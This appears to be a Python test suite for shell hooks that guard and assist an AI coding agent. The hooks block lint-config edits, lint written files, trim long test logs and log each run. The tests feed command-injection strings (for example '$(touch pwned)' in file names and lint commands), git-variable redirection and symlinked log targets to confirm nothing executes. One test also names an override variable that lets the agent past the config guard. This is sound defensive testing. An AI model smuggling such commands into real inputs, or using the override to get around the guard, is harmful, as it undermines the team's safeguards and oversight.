    def test_git_variables_in_the_environment_do_not_redirect_the_check(self):
        # A decoy repo whose origin/HEAD, origin/main and profile all equal what is on disk: if GIT_DIR (or its kin) were
        # honoured the hook would find a matching base branch and run the command.
        for env in ({"GIT_DIR": None}, {"GIT_DIR": None, "GIT_WORK_TREE": None}, {"GIT_OBJECT_DIRECTORY": None}, {"GIT_INDEX_FILE": "/nonexistent"}):
            repo = self.repo()
            decoy = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file} decoy"}}, name="decoy")
            decoy.commit_profile()
            repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file} decoy"}})
            given = {k: (str(decoy.root / (".git" if k == "GIT_DIR" else ".git/objects")) if v is None and k != "GIT_WORK_TREE" else str(decoy.root) if k == "GIT_WORK_TREE" else v)
                     for k, v in env.items()}
            r = self.lint(repo, repo.file("src/a.ts"), env=given)
            self.assertOneLine(r, "lint-on-write", str(env))
            self.assertEqual(self.recorded(repo), (None, None), str(env))

    def test_a_command_the_schema_would_refuse_is_not_run(self):
        bad = {'sh ./record.sh "{file}"': "double quote", "sh ./record.sh {file} \\": "backslash", "sh ./record.sh {file}\ntouch pwned": "control character",
               "sh ./record.sh": "no {file}", "sh ./record.sh {FILE}": "no {file}", "": "no {file}"}
        for command, why in bad.items():
            repo = self.repo(command)
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", command)
            self.assertIn(why, r.err)
            self.assertIn("the file was not linted", r.err)
            self.assertEqual((self.recorded(repo), repo.pwned()), ((None, None), []), command)
        for text in ['{"version": 2, "commands": {"lintFile": 5}}', '{"version": 2, "commands": {"lintFile": ["sh ./record.sh {file}"]}}',
                     '{"version": 2, "commands": {"lintFile": "sh ./record.sh {file}", "lintFile": "sh ./fail.sh {file}"}}',
                     '{"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}', "", "{ not json"]:
            repo = self.repo(profile=text)
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", text)
            self.assertEqual(self.recorded(repo), (None, None), text)

    def test_when_its_machinery_breaks_it_logs_one_line_and_lets_the_action_through(self):
        for command, status in [("no-such-linter-anywhere {file}", "127"), ("./not-executable.sh {file}", "126"), ("kill -9 $$ {file}", "137")]:
            repo = self.repo(command)
            repo.file("not-executable.sh", "exit 1\n")
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", command)
            self.assertIn(f"the lint command could not run (exit {status})", r.err)
        repo, plain = self.repo("sh ./fail.sh {file}"), Repo(self)
        target = repo.file("src/a.ts")
        no_awk = make_bin("lint-no-awk", shutil.which("sh"), shutil.which("awk"), drop=("awk",))
        alone = tempfile.mkdtemp(dir=WORK)
        shutil.copy(find_script("lint-on-write.sh"), alone)
        for label, extra in [("no awk", {"bin_dir": no_awk}), ("no helper", {"scripts": alone})]:
            self.assertOneLine(self.lint(repo, target, **extra), "lint-on-write", label)
            # Where the team is not set up, a broken hook says nothing at all.
            self.assertSilent(run("lint-on-write.sh", event("Write", {"file_path": str(plain.file("a.ts"))}), project=plain.root, **extra), label)
        for raw in ["", "not json", '{"tool_input":{"file_path":7}}', '{"tool_input":{"file_path":"a","file_path":"b"}}']:
            self.assertOneLine(run("lint-on-write.sh", raw=raw, project=repo.root), "lint-on-write", raw)
        self.assertEqual(self.recorded(repo), (None, None))


class TrimTestOutput(HookCase):
    """filter-test-output.sh: a long test log is replaced, for Claude, by its failure lines and its last lines."""
    KEEP = re.compile(
        r"(FAIL|✗|✘|×|●|AssertionError|Error:|TypeError|ReferenceError|expected|received|Test Files|Tests\s+\d|Snapshots|Duration|passed|failed|"
        r"skipped|flaky|timed out|Timeout|error TS\d+|\bat .+:\d+:\d+\)?$|^\s*-\s*\[|^\s+\d+\)\s|Unhandled|ELIFECYCLE|exit code|✖|⨯|Error\b)", re.IGNORECASE)
    ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")

    @classmethod
    def expected(cls, command, stdout, stderr="", interrupted=False):
        """What the hook must answer, worked out here the way the Python hook it replaces did: None, or the new stdout."""
        if not (re.search(r"\b(vitest|jest|playwright|mocha|pytest|cargo test|go test)\b", command) or re.search(r"\b(pnpm|npm|yarn|npx|bun|turbo)\b[^|;&]*\btest", command)):
            return None
        if re.search(r"\|\s*(grep|rg|tail|head|sed|awk|python)", command):
            return None
        text = stdout + ("\n" + stderr if stderr else "")
        lines = text.split("\n")
        if lines and lines[-1] == "":
            lines.pop()
        if len(lines) <= 120:
            return None
        kept, prev = [], False
        for line in lines:
            shown = cls.ANSI.sub("", line).replace("\r", "")
            hit = bool(shown.strip(" \t")) and bool(cls.KEEP.search(shown))
            if hit or (prev and shown.strip(" \t") and len(kept) < 400):
                kept.append(line)
                prev = hit
            else:
                prev = False
        if len(kept) >= len(lines) * 0.8:
            return None
        note = f"[bht-team hook: test output trimmed from {len(lines)} lines to the failure lines and the final summary. Re-run with | tail -n 200 if you need the raw log.]"
        return note + "\n\n" + "\n".join(kept[:400]) + "\n\n--- last lines ---\n" + "\n".join(lines[-15:]) + "\n"

    def payload(self, command, stdout, stderr="", interrupted=False):
        return event("Bash", {"command": command, "description": "Run the tests"}, name="PostToolUse",
                     tool_response={"stdout": stdout, "stderr": stderr, "interrupted": interrupted, "isImage": False})

    def trimmed(self, result):
        self.assertEqual((result.returncode, result.err), (0, ""))
        answer = json.loads(result.out)
        self.assertEqual(list(answer), ["hookSpecificOutput"])
        self.assertEqual(list(answer["hookSpecificOutput"]), ["hookEventName", "updatedToolOutput"])
        self.assertEqual(answer["hookSpecificOutput"]["hookEventName"], "PostToolUse")
        output = answer["hookSpecificOutput"]["updatedToolOutput"]
        self.assertEqual(sorted(output), ["interrupted", "isImage", "stderr", "stdout"])
        self.assertEqual((output["stderr"], output["isImage"]), ("", False))
        return output

    def log(self, seed, lines=400):
        rng = random.Random(seed)
        noise = [" ✓ src/thing.test.ts > does a thing {n}ms", "   \x1b[2m✓ quiet {n}\x1b[22m", "stdout | src/a.test.ts", "", "\t", "  rendering {n} items",
                 'log "quoted" and a back\\slash and C:\\new\\table {n}', "caf\u00e9 \U0001f600 ok {n}", "plain line {n}\r"]
        loud = [" \x1b[31mFAIL\x1b[39m src/b.test.ts > breaks {n}", "AssertionError: expected 1 to be 2", "    at Object.<anonymous> (src/b.test.ts:{n}:7)",
                "  - [ ] todo {n}", "   {n}) should work", " ✗ nope {n}", "TypeError: x is not a function", "2 errors found", "an error occurred", "Error",
                "src/a.ts(1,2): error TS2322: no", "\tTimeout of 5000ms", "● Suite › case", "Tests  3 failed | {n} passed (9)"]
        out = []
        for index in range(lines):
            pool = loud if rng.random() < 0.12 else noise
            out.append(rng.choice(pool).replace("{n}", str(index)))
        return "\n".join(out + [" Test Files  1 failed | 2 passed (3)", "      Tests  3 failed | 9 passed (12)", "   Duration  4.21s", ""])

    def test_a_long_test_log_is_trimmed_to_what_the_python_hook_kept(self):
        repo = Repo(self, {"version": 2})
        commands = ["pnpm test", "npm run test:unit -- --run", "npx vitest run", "yarn workspace web test", "bun test", "turbo run test --filter=web",
                    "cd apps/web && pytest -q", "cargo test", "go test ./...", "CI=1 jest --ci", "playwright test"]
        for seed in range(12):
            stdout, stderr = self.log(seed), ("" if seed % 3 else "warn: something\nDeprecationWarning: old\n")
            command = commands[seed % len(commands)]
            want = self.expected(command, stdout, stderr)
            self.assertIsNotNone(want, seed)
            for text in (json.dumps(self.payload(command, stdout, stderr)), json.dumps(self.payload(command, stdout, stderr), ensure_ascii=False, indent=2)):
                output = self.trimmed(run("filter-test-output.sh", raw=text, project=repo.root))
                self.assertEqual(output["stdout"], want, f"seed {seed}")
                self.assertEqual(output["interrupted"], False)
        self.assertEqual(self.trimmed(run("filter-test-output.sh", self.payload("npm test", self.log(1), interrupted=True), project=repo.root))["interrupted"], True)

    def test_what_is_not_a_long_test_log_is_left_alone(self):
        repo = Repo(self, {"version": 2})
        log = self.log(3)
        untouched = [("echo hi", log), ("npm run build", log), ("npmtest", log), ("git commit -m 'npm; test'", log), ("npm test | tail -n 40", log),
                     ("pnpm test 2>&1 | grep -c FAIL", log), ("npm test", "\n".join(["ok"] * 120)), ("npm test", ""), ("npm test", "FAIL x\n" * 300),
                     ("cat notes.md && contest", log)]
        for command, stdout in untouched:
            self.assertIsNone(self.expected(command, stdout), command)
            self.assertSilent(run("filter-test-output.sh", self.payload(command, stdout), project=repo.root), command)
        for response in ["Exit code 1\n" + log, None, 7, [log], {"output": log}, {"stdout": 5, "stderr": None}]:
            payload = event("Bash", {"command": "npm test"}, name="PostToolUse", tool_response=response)
            self.assertSilent(run("filter-test-output.sh", payload, project=repo.root), repr(response)[:60])
        self.assertSilent(run("filter-test-output.sh", event("Bash", {"command": ["npm", "test"]}, name="PostToolUse", tool_response={"stdout": log}), project=repo.root))

    def test_a_repo_with_no_profile_is_left_alone(self):
        plain = Repo(self)
        self.assertSilent(run("filter-test-output.sh", self.payload("npm test", self.log(4)), project=plain.root))
        self.assertSilent(run("filter-test-output.sh", self.payload("npm test", self.log(4)), cwd=plain.root))
        for raw in ["", "not json"]:
            self.assertSilent(run("filter-test-output.sh", raw=raw, project=plain.root), raw)
        # Without a project folder from Claude Code, the working directory the input names decides.
        repo = Repo(self, {"version": 2})
        named = self.payload("npm test", self.log(4))
        named["cwd"] = str(repo.root)
        self.trimmed(run("filter-test-output.sh", named, cwd=plain.root))

    def test_the_command_and_the_log_are_text_and_start_nothing(self):
        repo = Repo(self, {"version": 2})
        command = "npm test; $(touch pwned) `touch pwned` \"; touch pwned; '\n touch pwned"
        stdout = self.log(5) + "\n$(touch pwned) `touch pwned` FAIL\n\"}}],\"x\":{\"hookSpecificOutput\":1 FAIL\n\\\" \\\\ \\n FAIL\n" + "'; touch pwned; ' FAIL\n"
        output = self.trimmed(run("filter-test-output.sh", self.payload(command, stdout), project=repo.root, cwd=repo.root))
        self.assertEqual(output["stdout"], self.expected(command, stdout))
        self.assertIn('"}}],"x":{"hookSpecificOutput":1 FAIL', output["stdout"])
        self.assertIn('\\" \\\\ \\n FAIL', output["stdout"])
        self.assertEqual(repo.pwned(), [])

    def test_when_its_machinery_breaks_it_logs_one_line_and_leaves_the_output_alone(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        no_awk = make_bin("trim-no-awk", shutil.which("sh"), shutil.which("awk"), drop=("awk",))
        alone = tempfile.mkdtemp(dir=WORK)
        shutil.copy(find_script("filter-test-output.sh"), alone)
        payload = self.payload("npm test", self.log(6))
        for label, extra in [("no awk", {"bin_dir": no_awk}), ("no helper", {"scripts": alone})]:
            r = run("filter-test-output.sh", payload, project=repo.root, **extra)
            self.assertOneLine(r, "filter-test-output", label)
            self.assertIn("the output was left as it is", r.err)
            self.assertSilent(run("filter-test-output.sh", payload, project=plain.root, **extra), label)
        for raw in ["", "not json", json.dumps(payload)[:-1], b'{"tool_input":{"command":"npm test"},"tool_response":{"stdout":"\x01"}}']:
            self.assertOneLine(run("filter-test-output.sh", raw=raw, project=repo.root), "filter-test-output", repr(raw)[:60])

    def test_a_very_long_log_is_trimmed_in_time(self):
        repo = Repo(self, {"version": 2})
        stdout = self.log(7, lines=40000) + ("x" * 300000 + " at " * 50 + "\n") + "\\" * 200000 + "\n" + '"' * 200000
        r = run("filter-test-output.sh", self.payload("npm test", stdout), project=repo.root)
        self.assertEqual(self.trimmed(r)["stdout"], self.expected("npm test", stdout))
        self.assertLess(r.seconds, 15, f"{len(stdout)} bytes took {r.seconds:.1f}s")


class Welcome(HookCase):
    """welcome-once.sh: once per computer, in any repo, the first session is asked to open the welcome."""

    def test_it_asks_once_whether_or_not_the_repo_is_set_up(self):
        plain = Repo(self)
        home = tempfile.mkdtemp(dir=WORK)
        payload = {"session_id": "s", "hook_event_name": "SessionStart", "source": "startup", "cwd": str(plain.root)}
        first = run("welcome-once.sh", payload, project=plain.root, env={"HOME": home, "CI": ""})
        self.assertEqual((first.returncode, first.err), (0, ""))
        answer = json.loads(first.out)["hookSpecificOutput"]
        self.assertEqual(answer["hookEventName"], "SessionStart")
        self.assertIn("bht-team:welcome", answer["additionalContext"])
        self.assertRegex(pathlib.Path(home, ".claude", "bht-team", "welcome-shown").read_text(), r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ\n$")
        self.assertSilent(run("welcome-once.sh", payload, project=plain.root, env={"HOME": home, "CI": ""}))

    def test_it_reads_nothing_it_is_handed(self):
        home = tempfile.mkdtemp(dir=WORK)
        r = run("welcome-once.sh", raw="$(touch pwned) `touch pwned` not json", env={"HOME": home, "CI": "false"})
        self.assertIn("bht-team:welcome", json.loads(r.out)["hookSpecificOutput"]["additionalContext"])
        self.assertFalse(os.path.exists(os.path.join(WORK, "pwned")))
        # A marker folder that cannot be made keeps it quiet; a welcome on every session would be worse.
        blocked = tempfile.mkdtemp(dir=WORK)
        pathlib.Path(blocked, ".claude").write_text("a file where the folder should be")
        self.assertSilent(run("welcome-once.sh", raw="{}", env={"HOME": blocked, "CI": ""}))
        self.assertSilent(run("welcome-once.sh", raw="{}", env={"HOME": tempfile.mkdtemp(dir=WORK), "CI": "", "CLAUDE_CODE_REMOTE": "true"}))


class RunHook(HookCase):
    """run-hook.sh, the wrapper the hooks of a repo's own copy run through: it logs each run, the guard fails
    closed in a set-up repo, and every other hook fails open."""

    def copy(self, profile=True, scripts=("run-hook.sh", "_hook-lib.sh", "guard-lint-config.sh", "guard-subagent-posts.sh", "lint-on-write.sh", "filter-test-output.sh", "welcome-once.sh", "_node-path.sh"), extra=None):
        repo = Repo(self, {"version": 2} if profile else None)
        folder = repo.root / ".claude" / "bht" / "scripts"
        folder.mkdir(parents=True)
        for name in scripts:
            shutil.copy(find_script(name), folder / name)
        for name, body in (extra or {}).items():
            (folder / name).write_text(body)
        repo.scripts = folder
        repo.log = repo.root / ".claude" / "bht" / "logs" / "hooks.log"
        return repo

    def through(self, repo, script, payload=None, **more):
        return run("run-hook.sh", payload if payload is not None or "raw" in more else edit(repo.root / "eslint.config.js"), project=repo.root, scripts=repo.scripts, args=(script,), **more)

    @staticmethod
    def lines(repo, want=None):
        """The log's lines. After a block the line is written in the background, so with `want` this waits for that many."""
        deadline = time.monotonic() + 20
        while True:
            found = repo.log.read_text().splitlines() if repo.log.exists() else []
            if want is None or len(found) >= want or time.monotonic() > deadline:
                return found
            time.sleep(0.02)

    def test_each_run_is_one_log_line_and_the_guard_s_block_passes_through(self):
        repo = self.copy()
        blocked = self.through(repo, "guard-lint-config.sh")
        self.assertBlocked(blocked)
        self.lines(repo, 1)
        passed = self.through(repo, "guard-lint-config.sh", edit(repo.root / "src" / "a.ts"))
        self.assertSilent(passed)
        first, second = self.lines(repo)
        self.assertRegex(first, r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ\tguard-lint-config\.sh\tPreToolUse\tEdit\t" + re.escape(str(repo.root / "eslint.config.js")) + r"\t2\tblocked$")
        self.assertTrue(second.endswith(f"\tguard-lint-config.sh\tPreToolUse\tEdit\t{repo.root / 'src' / 'a.ts'}\t0\tok"), second)

    def test_a_hook_s_own_output_reaches_claude_code_unchanged(self):
        repo = self.copy()
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./fail.sh {file}"}})
        repo.file("fail.sh", 'echo "1:1 error"\nexit 1\n')
        repo.commit_profile()
        target = repo.file("src/a.ts")
        r = self.through(repo, "lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"))
        self.assertEqual((r.returncode, r.err), (0, ""))
        self.assertTrue(json.loads(r.out)["reason"].endswith("\n1:1 error"))
        self.assertTrue(self.lines(repo)[-1].endswith(f"\tlint-on-write.sh\tPostToolUse\tWrite\t{target}\t0\tok"))

    def test_a_broken_guard_blocks_in_a_set_up_repo_and_names_the_override(self):
        for label, kwargs in [("missing", {"scripts": ("run-hook.sh", "_hook-lib.sh")}), ("crashed", {"extra": {"guard-lint-config.sh": "exit 1\n"}}),
                              ("syntax error", {"extra": {"guard-lint-config.sh": "if then fi (\n"}})]:
            repo = self.copy(**kwargs)
            r = self.through(repo, "guard-lint-config.sh", edit(repo.root / "src" / "a.ts"))
            self.assertBlocked(r, label)
            self.assertIn(".claude/bht/logs/hooks.log", r.err)
            self.assertRegex(self.lines(repo, 1)[-1], r"\terror: the script guard-lint-config\.sh .* \(blocked\)$")
            self.assertEqual(self.through(repo, "guard-lint-config.sh", env={"BHT_ALLOW_LINT_CONFIG": "1"}).returncode, 0, label)
            # The same broken guard in a repo with no profile stops nothing.
            plain = self.copy(profile=False, **kwargs)
            r = self.through(plain, "guard-lint-config.sh")
            self.assertEqual((r.returncode, r.out), (0, ""), label)
            self.assertRegex(self.lines(plain)[-1], r" \(let through\)$")

    def test_every_other_broken_hook_is_logged_and_let_through(self):
        cases = [("lint-on-write.sh", {"extra": {"lint-on-write.sh": "echo boom >&2\nexit 1\n"}}), ("filter-test-output.sh", {"extra": {"filter-test-output.sh": "exit 2\n"}}),
                 ("welcome-once.sh", {"extra": {"welcome-once.sh": "kill -9 $$\n"}}), ("gone.sh", {}), ("", {}), ("../run-hook.sh", {}), (".hidden.sh", {}),
                 ("$(touch pwned).sh", {})]
        for script, kwargs in cases:
            repo = self.copy(**kwargs)
            r = self.through(repo, script)
            self.assertEqual((r.returncode, r.out), (0, ""), script)
            self.assertIn("the action was let through", r.err)
            self.assertRegex(self.lines(repo)[-1], r"\terror: .* \(let through\)$")
            self.assertEqual(repo.pwned(), [])

    def test_the_log_line_stays_one_line_whatever_the_path_holds(self):
        repo = self.copy()
        nasty = str(repo.root / "src" / ("a\tb\nc\rd\x1b[31m" + "e" * 600 + ".ts"))
        self.assertSilent(self.through(repo, "guard-lint-config.sh", edit(nasty)))
        for raw in ["", "not json", '{"hook_event_name":5,"tool_name":["x"]}']:
            self.through(repo, "welcome-once.sh", raw=raw)
        lines = self.lines(repo)
        self.assertEqual(len(lines), 4)
        for line in lines:
            self.assertEqual(len(line.split("\t")), 7, line)
        self.assertLess(len(lines[0]), 420)
        self.assertNotIn("\x1b", lines[0])
        self.assertTrue(lines[1].endswith("\twelcome-once.sh\t-\t-\t-\t0\tok"), lines[1])

    def test_a_log_that_cannot_be_written_stops_nothing(self):
        repo = self.copy()
        (repo.root / ".claude" / "bht" / "logs").write_text("a file where the folder should be")
        passed = self.through(repo, "guard-lint-config.sh", edit(repo.root / "src" / "a.ts"))
        self.assertEqual((passed.returncode, passed.out), (0, ""))
        self.assertIn("could not write the log", passed.err)
        self.assertBlocked(self.through(repo, "guard-lint-config.sh"))

    def test_nothing_is_logged_through_a_symlinked_logs_folder_or_log_file(self):
        for kind in ("folder", "file"):
            repo = self.copy()
            victim = pathlib.Path(repo.base, "victim")
            victim.mkdir()
            logs = repo.root / ".claude" / "bht" / "logs"
            if kind == "folder":
                os.symlink(victim, logs)
            else:
                logs.mkdir()
                (victim / "target.log").write_text("keep\n")
                os.symlink(victim / "target.log", logs / "hooks.log")
            r = self.through(repo, "guard-lint-config.sh", edit(repo.root / "src" / "a.ts"))
            self.assertEqual(r.returncode, 0, kind)
            self.assertIn("symlink", r.err, kind)
            self.assertBlocked(self.through(repo, "guard-lint-config.sh"), kind)  # a block still blocks, and still writes nothing
            self.assertEqual(sorted(p.name for p in victim.iterdir()), ["target.log"] if kind == "file" else [], kind)
            if kind == "file":
                self.assertEqual((victim / "target.log").read_text(), "keep\n")
            time.sleep(0.3)  # a block writes its log line in the background
            self.assertEqual(sorted(p.name for p in victim.iterdir()), ["target.log"] if kind == "file" else [], kind)

    def test_a_hard_linked_log_or_a_logs_folder_reached_through_a_link_gets_no_line(self):
        repo = self.copy()
        victim = pathlib.Path(repo.base, "victim.log")
        victim.write_text("keep\n")
        logs = repo.root / ".claude" / "bht" / "logs"
        logs.mkdir()
        os.link(victim, logs / "hooks.log")
        r = self.through(repo, "guard-lint-config.sh", edit(repo.root / "src" / "a.ts"))
        self.assertIn("hard link", r.err)
        self.assertEqual(victim.read_text(), "keep\n")
        # The folder is the project's own by name but lies elsewhere: .claude/bht itself is a link out of the project.
        other = self.copy()
        moved = pathlib.Path(other.base, "elsewhere")
        shutil.move(str(other.root / ".claude" / "bht"), moved)
        os.symlink(moved, other.root / ".claude" / "bht")
        r = self.through(other, "guard-lint-config.sh", edit(other.root / "src" / "a.ts"))
        self.assertIn("outside the project", r.err)
        self.assertFalse((moved / "logs" / "hooks.log").exists())

    def test_a_block_does_not_wait_for_the_log(self):
        # Reading a large input again for the log must not hold back the block past the hook's time limit.
        repo = self.copy()
        slow_date = '#!/bin/sh\n"%s" 3\necho 2026-01-01T00:00:00Z\n' % shutil.which("sleep")
        bin_dir = make_bin("slow-date", shutil.which("sh"), shutil.which("awk"), drop=("date",), extra={"date": slow_date})
        r = run("run-hook.sh", edit(repo.root / "eslint.config.js"), project=repo.root, scripts=repo.scripts, args=("guard-lint-config.sh",), bin_dir=bin_dir)
        self.assertBlocked(r)
        self.assertLess(r.seconds, 2.5)
        self.assertTrue(self.lines(repo, 1)[-1].endswith("\t2\tblocked"))

    def test_the_wrapper_and_the_hooks_agree_on_which_hook_fails_closed(self):
        text = (find_script("run-hook.sh")).read_text()
        # Two guards block and pass their block on; only the lint-config guard is failed closed when it breaks (the subagent
        # guard blocks inside a subagent only, so a broken one lets the call through rather than stop every shell command).
        self.assertEqual(sorted(set(re.findall(r"[\w-]+\.sh", "\n".join(line for line in text.splitlines() if "guard" in line and not line.startswith("#"))))),
                         ["guard-lint-config.sh", "guard-subagent-posts.sh"])
        broken = text[text.index("broken() {"):text.index("case $NAME in\n  '' | */*")]
        self.assertEqual(sorted(set(re.findall(r"[\w-]+\.sh", broken))), ["guard-lint-config.sh"])
        self.assertNotIn("onFailure", HOOKS_JSON.read_text())


class EveryShellAndAwk(HookCase):
    """The main cases again under each shell and awk pair this computer has, with python3, node and jq hidden."""

    def test_each_hook_does_its_job_with_nothing_but_a_shell_and_awk(self):
        self.assertTrue(WORLDS)
        for world, folder in WORLDS:
            with self.subTest(world=world):
                repo, plain = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./lint.sh '{file}'"}}), Repo(self)
                repo.file("lint.sh", 'printf "%s" "$1" >"$REC"\nprintf "%s\\n" "bad \\"thing\\" in $1"\nexit 1\n')
                repo.commit_profile()
                rec = os.path.join(repo.base, "rec")
                name = "it's a $(touch pwned) `touch pwned` \"file\"\n.ts"
                target = repo.file("src/" + name)
                config = repo.root / "pkg" / "ESLint.config.MJS"
                guard = [json.dumps(edit(config)), json.dumps(edit(f"{repo.root}/src/../pkg/.prettierrc"), indent=2),
                         '{"tool_input":{"content":"\\"file_path\\": \\"x\\"\\\\","\\u0066ile_path":"%s/\\u002eeslintrc"}}' % repo.root]
                for text in guard:
                    self.assertBlocked(run("guard-lint-config.sh", raw=text, project=repo.root, bin_dir=folder), text[:80])
                    self.assertBlocked(run("guard-lint-config.sh", raw=text, project=plain.root, bin_dir=folder), text[:80])
                self.assertBlocked(run("guard-lint-config.sh", raw="not json", project=repo.root, bin_dir=folder))
                self.assertSilent(run("guard-lint-config.sh", edit(target), project=repo.root, bin_dir=folder))
                self.assertSilent(run("guard-lint-config.sh", edit(plain.root / "eslint.config.js"), project=plain.root, bin_dir=folder))
                self.assertSilent(run("guard-lint-config.sh", raw="not json", project=plain.root, bin_dir=folder))

                lint = run("lint-on-write.sh", event("Write", {"file_path": str(target), "content": "x" * 50000}, name="PostToolUse"), project=repo.root, env={"REC": rec}, bin_dir=folder)
                self.assertEqual((lint.returncode, lint.err), (0, ""))
                self.assertTrue(json.loads(lint.out)["reason"].endswith(f'\nbad "thing" in {target}'), lint.out)
                self.assertEqual(pathlib.Path(rec).read_text(), str(target))
                self.assertSilent(run("lint-on-write.sh", event("Write", {"file_path": str(plain.file("a.ts"))}, name="PostToolUse"), project=plain.root, bin_dir=folder))
                self.assertOneLine(run("lint-on-write.sh", raw="not json", project=repo.root, bin_dir=folder), "lint-on-write")
                for refused in ("sh ./lint.sh {file}\ntouch pwned", 'sh ./lint.sh "{file}"', "sh ./lint.sh {file} \\", "sh ./lint.sh"):
                    other = Repo(self, {"version": 2, "commands": {"lintFile": refused}})
                    other.commit_profile()
                    self.assertOneLine(run("lint-on-write.sh", event("Write", {"file_path": str(other.file("a.ts"))}, name="PostToolUse"), project=other.root, bin_dir=folder), "lint-on-write", refused)
                    self.assertEqual(other.pwned(), [])

                case = TrimTestOutput()
                stdout, stderr = case.log(11), "warn: a\tb \"c\" \\d\n"
                for text in (json.dumps(case.payload("pnpm test", stdout, stderr)), json.dumps(case.payload("pnpm test", stdout, stderr), ensure_ascii=False, indent=1)):
                    trim = run("filter-test-output.sh", raw=text, project=repo.root, bin_dir=folder)
                    self.assertEqual((trim.returncode, trim.err), (0, ""))
                    self.assertEqual(json.loads(trim.out)["hookSpecificOutput"]["updatedToolOutput"]["stdout"], case.expected("pnpm test", stdout, stderr))
                self.assertSilent(run("filter-test-output.sh", case.payload("pnpm test", stdout), project=plain.root, bin_dir=folder))
                self.assertSilent(run("filter-test-output.sh", case.payload("echo hi", stdout), project=repo.root, bin_dir=folder))

                home = tempfile.mkdtemp(dir=WORK)
                welcome = run("welcome-once.sh", raw="{}", env={"HOME": home, "CI": ""}, bin_dir=folder)
                self.assertIn("bht-team:welcome", json.loads(welcome.out)["hookSpecificOutput"]["additionalContext"])
                self.assertSilent(run("welcome-once.sh", raw="{}", env={"HOME": home, "CI": ""}, bin_dir=folder))

                copy = RunHook.copy(self)
                wrapped = run("run-hook.sh", edit(copy.root / ".editorconfig"), project=copy.root, scripts=copy.scripts, args=("guard-lint-config.sh",), bin_dir=folder)
                self.assertBlocked(wrapped)
                self.assertTrue("\n".join(RunHook.lines(copy, 1) + [""]).endswith(f"\tguard-lint-config.sh\tPreToolUse\tEdit\t{copy.root / '.editorconfig'}\t2\tblocked\n"))
                self.assertEqual(repo.pwned() + copy.pwned(), [])

    def test_a_python_node_or_jq_on_the_path_is_never_called(self):
        calls = os.path.join(WORK, "forbidden-calls")
        trap = '#!/bin/sh\necho "$0 $*" >>"%s"\nexit 97\n' % calls
        folder = make_bin("tripwire", shutil.which("sh"), shutil.which("awk"), extra={tool: trap for tool in FORBIDDEN})
        repo = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./lint.sh {file}"}})
        repo.file("lint.sh", "echo bad\nexit 1\n")
        repo.commit_profile()
        target = repo.file("src/a.ts")
        case = TrimTestOutput()
        self.assertBlocked(run("guard-lint-config.sh", edit(repo.root / "eslint.config.js"), project=repo.root, bin_dir=folder))
        self.assertIn("bad", run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=repo.root, bin_dir=folder).out)
        self.assertIn("trimmed", run("filter-test-output.sh", case.payload("npm test", case.log(2)), project=repo.root, bin_dir=folder).out)
        self.assertIn("welcome", run("welcome-once.sh", raw="{}", env={"HOME": tempfile.mkdtemp(dir=WORK), "CI": ""}, bin_dir=folder).out)
        copy = RunHook.copy(self)
        self.assertBlocked(run("run-hook.sh", edit(copy.root / ".eslintrc"), project=copy.root, scripts=copy.scripts, args=("guard-lint-config.sh",), bin_dir=folder))
        self.assertFalse(os.path.exists(calls), pathlib.Path(calls).read_text() if os.path.exists(calls) else "")


if __name__ == "__main__":
    unittest.main()
